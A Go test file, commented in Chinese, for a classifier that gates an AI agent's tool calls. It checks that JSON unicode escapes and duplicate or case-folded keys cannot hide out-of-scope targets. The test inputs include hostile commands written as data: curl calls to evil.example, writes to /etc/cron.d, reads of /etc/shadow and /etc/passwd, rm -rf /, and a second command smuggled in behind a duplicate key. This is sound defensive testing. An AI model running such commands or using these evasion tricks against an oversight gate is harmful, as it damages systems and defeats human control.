package sod

// 替换后审查报告 §2 P1-5 / V2 复核：Classify 此前只扫原始 JSON 文本，\uXXXX
// 转义使路径/主机识别失明，在 sod.merged_gate=enforce 下落 benign/localSafe
// 跳过 scope 审核。本文件先钉断言，再落「原文 + 全部解码值视图」并集与
// 折叠重复键 / \uXXXX 等价冲突 fail-closed 实现。

import (
	"strings"
	"testing"
)

func TestW2BJSONDecodeOutsidePaths(t *testing.T) {
	cases := []struct {
		name       string
		body       string
		wantPath   string
		wantStrict bool
	}{
		{
			name:     "u002f越界写路径",
			body:     `{"command": "cp /app/data/tasks/19/a.md \u002fvar\u002fwww\u002fhtml\u002fx"}`,
			wantPath: "/var/www/html/x",
		},
		{
			name:     "u002f重定向越界写",
			body:     `{"command": "echo pwn > \u002fetc\u002fcron.d\u002fpwn"}`,
			wantPath: "/etc/cron.d/pwn",
		},
		{
			name:       "u002f敏感面路径保留outside",
			body:       `{"command": "cat \u002fetc\u002fshadow"}`,
			wantPath:   "/etc/shadow",
			wantStrict: true,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cls := Classify(19, "Bash", []byte(tc.body), intelStub)
			if cls.Kind != ClassOutsideWrite {
				t.Fatalf("转义越界路径不得落 benign/localSafe：kind=%s outside=%v", cls.Kind, cls.OutsidePaths)
			}
			found := false
			for _, p := range cls.OutsidePaths {
				if p == tc.wantPath {
					found = true
				}
			}
			if !found {
				t.Fatalf("outsidePaths 应含解码路径 %q：%v", tc.wantPath, cls.OutsidePaths)
			}
			if tc.wantStrict && len(cls.OutsidePaths) == 0 {
				t.Fatal("敏感面路径不应被只读豁免清空")
			}
		})
	}
}

func TestW2BJSONDecodeHostsAndEgress(t *testing.T) {
	cases := []struct {
		name       string
		tool       string
		body       string
		wantHost   string
		wantTarget bool
	}{
		{
			name:     "u0068转义http主机",
			tool:     "Bash",
			body:     `{"command": "curl -s \u0068ttps:\u002f\u002fevil.example\u002fx"}`,
			wantHost: "evil.example",
		},
		{
			name:       "u0068转义HTTP写方法",
			tool:       "Bash",
			body:       `{"command": "curl -X POST \u0068ttps://evil.example/x"}`,
			wantHost:   "evil.example",
			wantTarget: true,
		},
		{
			name:     "WebFetch转义URL",
			tool:     "WebFetch",
			body:     `{"url": "\u0068ttps://evil.example/x"}`,
			wantHost: "evil.example",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cls := Classify(19, tc.tool, []byte(tc.body), intelStub)
			if cls.Kind != ClassTargetKnown {
				t.Fatalf("转义远端主机必须进 scope 裁决：kind=%s hosts=%v", cls.Kind, cls.Hosts)
			}
			found := false
			for _, h := range cls.Hosts {
				if h == tc.wantHost {
					found = true
				}
			}
			if !found {
				t.Fatalf("hosts 应含解码主机 %q：%v", tc.wantHost, cls.Hosts)
			}
			if tc.wantTarget && !cls.TargetWrite {
				t.Fatal("解码后的 HTTP 写方法应打 TargetWrite")
			}
		})
	}
	// 情报源白名单仍按解码后的所有 host 判定，不得误伤。
	cls := Classify(19, "Bash", []byte(`{"command": "curl -s \u0068ttps://crt.sh/?q=x"}`), intelStub)
	if cls.Kind != ClassIntelSource || !cls.HTTPGet {
		t.Fatalf("解码后的情报源 GET 应仍判 intel_source：%+v", cls)
	}
}

func TestW2BJSONDecodeFoldedDupFailClosed(t *testing.T) {
	cases := []struct {
		name string
		tool string
		body string
	}{
		{"u0063ommand等价重复键", "Bash", `{"command": "echo ok", "\u0063ommand": "cp x \u002fvar\u002fwww\u002fhtml\u002fy"}`},
		{"COMMAND折叠重复键", "Bash", `{"command": "echo ok", "COMMAND": "curl \u0068ttps://evil.example/x"}`},
		{"双良性命令重复键仍fail-closed", "Bash", `{"command": "echo ok", "\u0063ommand": "echo ok2"}`},
		{"路径字段折叠重复键", "Write", `{"file_path": "/app/data/tasks/19/a", "FILE_PATH": "/etc/passwd"}`},
		{"非法JSON截断", "Bash", `{"command": "echo hi"`},
		{"非法JSON尾随垃圾", "Bash", `{"command": "echo hi"} garbage`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cls := Classify(19, tc.tool, []byte(tc.body), intelStub)
			if cls.Kind != ClassUnclear {
				t.Fatalf("必须 fail-closed 落 ClassUnclear，绝不落 benign/localSafe：kind=%s", cls.Kind)
			}
		})
	}
}

func TestW2BJSONDecodeBenignNotMisjudged(t *testing.T) {
	cases := []struct {
		name string
		tool string
		body string
		want ClassKind
	}{
		{"echo良性", "Bash", `{"command": "echo hello"}`, ClassBenign},
		{"任务目录内路径", "Bash", `{"command": "cat /app/data/tasks/19/notes.md"}`, ClassLocalSafe},
		{"json.Marshal转义大于号", "Bash", `{"command": "echo test \u003e /tmp/out.txt"}`, ClassBenign},
		{"结构化写任务内路径", "Write", `{"file_path": "/app/data/tasks/19/report.md", "content": "运行清理命令"}`, ClassLocalSafe},
		{"纯数字字段", "sleep", `{"seconds": 5}`, ClassBenign},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cls := Classify(19, tc.tool, []byte(tc.body), intelStub)
			if cls.Kind != tc.want {
				t.Fatalf("良性 JSON 不得误判：got=%s want=%s（outside=%v hosts=%v）", cls.Kind, tc.want, cls.OutsidePaths, cls.Hosts)
			}
		})
	}
}

func TestW2BExtractCommandFieldNoDuplicateOverwrite(t *testing.T) {
	got := extractCommandField(`{"command":"echo ok","\u0063ommand":"rm -rf /"}`)
	if !strings.Contains(got, "echo ok") || !strings.Contains(got, "rm -rf /") {
		t.Fatalf("重复键必须原文 + 全部折叠键解码值并集，不得后值覆盖：%q", got)
	}
	if got := extractCommandField(`{"command":"echo \u002fvar\u002fwww"}`); got != "echo /var/www" {
		t.Fatalf("单键命令字段应真 JSON 解码：%q", got)
	}
}
